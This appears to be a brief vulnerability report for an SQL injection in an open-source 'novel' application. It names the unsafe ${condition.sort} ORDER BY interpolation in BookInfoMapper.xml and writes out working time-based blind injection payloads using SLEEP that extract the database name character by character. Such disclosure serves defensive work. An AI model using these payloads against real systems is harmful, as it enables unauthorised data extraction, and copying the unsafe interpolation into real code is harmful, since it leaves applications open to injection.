



# SQL injection vulnerability in novel

path：novel\src\main\resources\mapper\BookInfoMapper.xml

The `BookInfoMapper.xml` mapping file contains unsafe SQL statements.：order by

sink：${condition.sort}

![image-20250405223406637](img/image-20250405223406637.png)

source：condition

![image-20250405223522890](img/image-20250405223522890.png)

prove：

sort=(IF(SUBSTRING(DATABASE(),1,1)%3d'a',+SLEEP(5),+1))

![](img/image-20250405223102975.png)

sort=(IF(SUBSTRING(DATABASE(),1,1)%3d'n',+SLEEP(5),+1))

![](img/image-20250405223125369.png)

success to extract the database name "novel" character by character through different responses.